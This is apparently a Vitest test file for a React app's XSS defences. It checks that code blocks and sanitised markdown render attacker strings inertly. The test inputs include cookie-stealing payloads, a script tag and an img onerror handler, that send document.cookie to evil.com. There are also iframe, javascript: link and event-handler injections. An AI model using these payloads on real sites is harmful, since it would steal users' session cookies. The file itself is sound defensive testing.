/**
 * XSS defences (PRD 5.5, CLAUDE.md rule 6). The payloads below are the deliberately hostile attacker
 * strings named in the PRD; these are validation tests (they assert that dangerous input is neutralised),
 * so they do not violate the no-mock-data rule.
 */
import { renderToStaticMarkup } from "react-dom/server";
import { createRoot } from "react-dom/client";
import { act } from "react";
import { describe, expect, it } from "vitest";
import { CodeBlock, Mono, SafeMarkdown } from "./safe";

const SCRIPT = `<script>fetch('https://evil.com?'+document.cookie)</script>`;
const IMG = `<img src=x onerror="fetch('https://evil.com?'+document.cookie)">`;

function mount(node: React.ReactElement): HTMLElement {
  (globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }).IS_REACT_ACT_ENVIRONMENT = true;
  const host = document.createElement("div");
  document.body.appendChild(host);
  act(() => createRoot(host).render(node));
  return host;
}

describe("raw attacker text is escaped, never parsed", () => {
  it("CodeBlock renders a script payload as text", () => {
    const html = renderToStaticMarkup(<CodeBlock text={`GET /?q=${SCRIPT}`} />);
    expect(html).not.toContain("<script");
    expect(html).toContain("&lt;script&gt;");
    const host = mount(<CodeBlock text={`GET /?q=${SCRIPT}`} />);
    expect(host.querySelector("script")).toBeNull();
    expect(host.querySelector("pre > code")?.textContent).toContain(SCRIPT);
  });

  it("an onerror image payload stays inert text", () => {
    const host = mount(<Mono>{IMG}</Mono>);
    expect(host.querySelector("img")).toBeNull();
    expect(host.textContent).toContain("onerror");
  });
});

describe("LLM markdown is sanitised", () => {
  const render = (md: string) => mount(<SafeMarkdown text={md} />);

  it("drops script, iframe, object and embed", () => {
    const host = render(
      `Hello\n\n${SCRIPT}\n\n<iframe src="https://evil.com"></iframe>\n\n<object data="x"></object><embed src="x">`,
    );
    for (const tag of ["script", "iframe", "object", "embed"]) expect(host.querySelector(tag)).toBeNull();
    expect(host.textContent).toContain("Hello");
  });

  it("removes event-handler attributes and inline styles", () => {
    const host = render(`${IMG}\n\n<p onclick="alert(1)" style="position:fixed">click</p>`);
    expect(host.querySelector("img")).toBeNull();
    expect(host.querySelectorAll("[onclick],[onerror],[style]").length).toBe(0);
  });

  it("neutralises javascript: links but keeps https links hardened", () => {
    const host = render(`[bad](javascript:alert(document.cookie)) and [good](https://attack.mitre.org/techniques/T1190/)`);
    const links = [...host.querySelectorAll("a")];
    expect(links.some((a) => (a.getAttribute("href") ?? "").toLowerCase().startsWith("javascript"))).toBe(false);
    const good = links.find((a) => a.getAttribute("href")?.startsWith("https://attack.mitre.org"));
    expect(good?.getAttribute("rel")).toContain("noopener");
  });

  it("still renders ordinary markdown", () => {
    const host = render("**bold** text\n\n- one\n- two");
    expect(host.querySelector("strong")?.textContent).toBe("bold");
    expect(host.querySelectorAll("li").length).toBe(2);
  });
});
